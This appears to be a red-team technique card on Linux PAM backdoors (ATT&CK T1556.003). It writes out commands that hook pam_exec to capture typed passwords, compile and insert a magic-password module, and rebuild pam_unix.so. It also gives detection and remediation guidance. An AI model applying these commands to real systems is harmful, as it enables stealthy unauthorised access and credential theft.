---
id: PERS-LINUX-PAM-BACKDOOR
title: "Malicious PAM Module / PAM Backdoor"
category: persistence
attack: ["T1556.003"]
platforms: ["linux"]
tags: ["pam", "authentication", "backdoor", "pam_exec", "credential-capture"]
tools: ["gcc", "pam_exec", "libpam-dev"]
risk: medium
---
# Malicious PAM Module / PAM Backdoor

> **ATT&CK:** T1556.003 · **Category:** Persistence · **Platforms:** linux · **OPSEC risk:** medium

## Overview

Pluggable Authentication Modules (PAM) sit in the auth path of SSH, login, sudo and su, so modifying PAM gives an operator both persistence and credential access. Common approaches: hook the stock pam_exec.so to run a script (and capture typed passwords) on every authentication; drop a custom module that returns PAM_SUCCESS for a hardcoded 'magic' password; or recompile pam_unix.so to accept a universal password while keeping the legitimate filename. All require root to edit /etc/pam.d or the module directory and let any account be accessed with the attacker's secret.

## Commands

```bash
# Runs <SCRIPT>.sh on every SSH authentication with PAM_USER/PAM_RHOST in the environment (beacon/log); pam_exec is a stock module.
echo 'auth optional pam_exec.so seteuid /usr/local/sbin/<SCRIPT>.sh' >> /etc/pam.d/sshd
# expose_authtok passes the typed password to the script on stdin — plaintext credential harvesting at login.
echo 'auth optional pam_exec.so expose_authtok /usr/local/sbin/<LOGGER>.sh' >> /etc/pam.d/common-auth
# Builds a malicious module whose pam_sm_authenticate returns PAM_SUCCESS for a hardcoded <PASS>; path differs by distro/arch.
gcc -shared -fPIC -o /lib/x86_64-linux-gnu/security/<MOD>.so <SRC>.c -lpam
# Placed as 'sufficient' before pam_unix so the magic <PASS> logs in as any user; use /etc/pam.d/sshd or system-auth on RHEL.
sed -i '1i auth sufficient <MOD>.so' /etc/pam.d/common-auth
# Rebuilds the stock pam_unix.so so the legitimate filename stays — harder to spot than a new module, but package verification detects it.
apt-get source libpam-modules && <edit pam_unix auth to accept magic password> && make && cp pam_unix.so /lib/x86_64-linux-gnu/security/
# Hunt/verify: review PAM config for added lines and list the module directory with timestamps.
grep -RnoE 'pam_exec|sufficient' /etc/pam.d/; ls -la --time-style=full-iso /lib*/security/ /usr/lib*/security/ 2>/dev/null
```

## Detection & OPSEC

/etc/pam.d/* and the PAM module directories (/lib*/security, /usr/lib*/security) change very rarely, so any modification is high-signal for FIM (AIDE/Tripwire) and auditd watch rules. Package verification (dpkg --verify libpam-modules, rpm -V pam) flags a patched/replaced pam_unix.so or an unsigned new module. A magic-password backdoor is stealthy at the log layer — it yields valid-looking successful logins with normal pam_unix logging and no failed attempts — but the on-disk module and config artifacts remain detectable, new .so files have odd mtimes/ownership, and pam_exec scripts spawn children parented by sshd/login (anomalous). Net: quiet in auth logs, trivially caught by file integrity and package verification.

## Remediation

Apply FIM plus auditd rules (-w /etc/pam.d/ -p wa and -w on the security module directory, with distro equivalents) and alert on any PAM config or module change. Run periodic package integrity verification (dpkg --verify / rpm -Va) to detect a modified pam_unix.so and alert on new or unsigned modules. Restrict write access to PAM config and module directories to root, inventory PAM modules with osquery/EDR, and centralize auth logs to a SIEM to correlate successful logins against expected sources and MFA. To recover, reinstall libpam/pam from trusted repositories, remove rogue modules and config lines, and rotate all credentials since a backdoor may have harvested them.

## References

- https://attack.mitre.org/techniques/T1556/003/
- https://man7.org/linux/man-pages/man8/pam_exec.8.html
- https://pentestlab.blog/2018/07/04/persistence-pam/

